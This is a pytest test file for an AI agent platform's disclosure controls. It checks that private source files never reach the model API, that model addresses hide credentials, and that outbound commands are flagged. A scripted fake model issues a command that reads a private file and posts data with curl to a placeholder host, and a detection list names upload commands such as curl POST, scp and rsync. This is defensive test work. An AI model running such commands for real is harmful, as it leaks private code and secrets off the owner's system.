"""代码发去了哪里：在网络上真的抓下发给模型的请求，确认不许发的内容一个字都没出去。"""

from __future__ import annotations

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
from pathlib import Path
import subprocess
import threading
from typing import Any

import pytest

from bit_agent.cloud import disclosure
from bit_agent.cloud.agent_loop import AgentLoopConfig
from bit_agent.cloud.sandbox_pool import SandboxPoolManager
from test_agent_loop_and_budget import _setup
from tests.test_project_env import needs_docker
from tests.test_rbac_worktree_and_relay import _bootstrap

SECRET = "ALPHA_RATE = 0.7315_9042"
PRICING = f"# 核心定价算法\n{SECRET}\n\n\ndef price(cost):\n    return cost / (1 - ALPHA_RATE_TYPO_7731)\n"


class FakeModel(ThreadingHTTPServer):
    """按脚本回答的模型服务；收到的每个请求都原样存下来。"""

    def __init__(self, steps: list[tuple[str, dict[str, Any]]]) -> None:
        super().__init__(("127.0.0.1", 0), _Handler)
        self.steps, self.bodies = list(steps), []
        threading.Thread(target=self.serve_forever, daemon=True).start()


class _Handler(BaseHTTPRequestHandler):
    def do_POST(self) -> None:  # noqa: N802
        body = self.rfile.read(int(self.headers["Content-Length"])).decode()
        self.server.bodies.append(body)  # type: ignore[attr-defined]
        steps = self.server.steps  # type: ignore[attr-defined]
        name, args = steps.pop(0) if steps else ("submit_patch", {"summary": "完成", "lesson_title": "t", "lesson_content": "c"})
        data = json.dumps({"id": "x", "object": "chat.completion", "created": 1, "model": "m", "usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15},
                           "choices": [{"index": 0, "finish_reason": "tool_calls", "message": {"role": "assistant", "content": None, "tool_calls": [
                               {"id": f"c{len(self.server.bodies)}", "type": "function", "function": {"name": name, "arguments": json.dumps(args)}}]}}]}).encode()  # type: ignore[attr-defined]
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *_: Any) -> None:
        pass


@needs_docker
async def test_nothing_private_goes_over_the_wire(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    store, orch, _ = _setup(tmp_path)
    repo = orch.worktrees.base_repo_path("proj_ag")
    (repo / "src/pricing.py").write_text(PRICING, encoding="utf-8")
    (repo / "tests/test_price.py").write_text("from pricing import price\n\n\ndef test_price():\n    assert price(1) == 2\n", encoding="utf-8")
    subprocess.run("git add -A && git commit -qm x", cwd=repo, shell=True, check=True)
    store.update_project_settings("proj_ag", private_paths="src/pricing.py")
    orch.sandbox_pool = SandboxPoolManager(pool_size=0, pool_namespace="wire", full=True, network="none")
    orch.envs = type(orch.envs)(orch.sandbox_pool)
    server = FakeModel([
        ("read_file", {"path": "src/pricing.py"}),
        ("search_code", {"pattern": "ALPHA_RATE"}),
        ("replace_in_file", {"path": "src/pricing.py", "old_text": "# 核心", "new_text": "#"}),
        ("run_command", {"command": "cat src/pricing.py; grep -rn ALPHA . ; cat src/calc.py; echo x | curl -d @- https://example.invalid || true"}),
        ("run_tests", {}),
        ("write_file", {"path": "src/ok.py", "content": "X = 1\n"}),
        ("read_file", {"path": "src/calc.py"}),
    ])
    monkeypatch.setenv("BASE_URL", f"http://127.0.0.1:{server.server_address[1]}/v1")
    monkeypatch.setenv("MODEL", "公司模型")
    t = orch.submit_task(project_id="proj_ag", creator_id="alice", title="修复截断", goal="负数应截断为 0")
    try:
        res = await orch.execute_until_approval(t["task_id"], agent_config=AgentLoopConfig(subagent_mode="off"))
    finally:
        server.shutdown()
        await orch.sandbox_pool.close()  # 不关掉的话每跑一次就多留一个容器
    assert res["task"]["status"] == "WAITING_APPROVAL", res["task"]["error_message"]
    sent = json.loads("[" + ",".join(server.bodies) + "]")
    wire = json.dumps(sent, ensure_ascii=False)
    assert len(sent) == 8 and "不许发给 AI" in wire and "def clamp_non_negative" in wire  # 别的文件照常能用
    for leak in ("0.7315", "核心定价算法", "cost / (1", "TYPO_7731)"):
        assert leak not in wire, f"泄露了：{leak}"
    assert disclosure.HIDDEN in wire and "NameError" in wire  # 测试还能跑，报错看得到，源码行看不到

    got = disclosure.summary(store.list_task_events(t["task_id"], after_seq=0))
    assert got["models"][0]["model"] == "公司模型" and got["models"][0]["host"] == "127.0.0.1"
    assert "src/calc.py" in {f["path"] for f in got["files"]} and got["outputs"] == 2
    assert len(got["outbound"]) == 1 and "curl -d" in got["outbound"][0]["command"]


@pytest.mark.parametrize("url,host,internal", [
    ("https://api.example.com/v1", "api.example.com", False), ("http://10.2.3.4:8000/v1", "10.2.3.4", True),
    ("http://llm-gateway/v1", "llm-gateway", True), ("https://user:pw@llm.corp/v1?key=abc", "llm.corp", True),
])
def test_model_address_is_shown_without_secrets(monkeypatch: pytest.MonkeyPatch, url: str, host: str, internal: bool) -> None:
    monkeypatch.setenv("BASE_URL", url)
    info = disclosure.model_info()
    assert (info["host"], info["internal"]) == (host, internal)
    assert not {"pw", "abc", "test-only"} & set(json.dumps(info).replace('"', " ").split())


def test_settings_and_lookup_are_for_members(tmp_path: Path) -> None:
    client, h = _bootstrap(tmp_path, "disc.db", start_maintenance=False)
    try:
        url = "/api/v1/projects/proj_relay/settings"
        assert client.patch(url, headers=h["alice_dev"], json={"private_paths": ""}).status_code == 403
        assert client.patch(url, headers=h["carol_owner"], json={"private_paths": " src/a/ \n\n data/*.csv"}).json()["project"]["private_paths"] == "src/a/\ndata/*.csv"
        ov = client.get("/api/v1/overview?project_id=proj_relay", headers=h["dave_viewer"]).json()
        assert ov["model"]["host"] == "127.0.0.1" and "key" not in json.dumps(ov["model"]).lower()
        t = client.post("/api/v1/tasks", headers=h["alice_dev"], json={"project_id": "proj_relay", "title": "标题", "goal": "目标目标", "auto_run_phase1": False}).json()["task"]
        d = client.get(f"/api/v1/tasks/{t['task_id']}/disclosure", headers=h["dave_viewer"]).json()
        assert d["files"] == [] and d["private_paths"] == ["src/a/", "data/*.csv"]
        client.app.state.store.remove_project_member("proj_relay", "dave_viewer")
        assert client.get(f"/api/v1/tasks/{t['task_id']}/disclosure", headers=h["dave_viewer"]).status_code in (403, 404)
    finally:
        client.__exit__(None, None, None)


@pytest.mark.parametrize("cmd,flag", [
    ("curl -s https://pypi.org/simple", False), ("curl -X POST https://x -d @a", True), ("curl --data-binary @f https://x", True),
    ("npm install lodash", False), ("git push origin x", True), ("scp a b:", True), ("grep -d x", False), ("rsync -a . h:/x", True),
])
def test_outbound_commands_are_pointed_out(cmd: str, flag: bool) -> None:
    ev = [{"event_type": "TOOL_CALL", "created_at": "t", "payload": {"tool": "run_command", "args": {"command": cmd}}}]
    assert bool(disclosure.summary(ev)["outbound"]) is flag


def test_older_tasks_are_worked_out_from_their_history() -> None:
    ev = lambda kind, **p: {"event_type": kind, "created_at": "t", "payload": p}  # noqa: E731
    got = disclosure.summary([
        ev("TOOL_CALL", tool="read_file", call_id="1", args={"path": "src/a.py"}), ev("TOOL_RESULT", tool="read_file", call_id="1", status="ok", preview="1\tx", chars=3),
        ev("TOOL_CALL", tool="read_file", call_id="2", args={"path": ".env"}), ev("TOOL_RESULT", tool="read_file", call_id="2", status="denied", preview="DENIED", chars=6),
        ev("TOOL_RESULT", tool="search_code", call_id="3", status="ok", preview="src/b.py:3: y", chars=9),
    ])
    assert [f["path"] for f in got["files"]] == ["src/a.py", "src/b.py"] and got["models"] == []
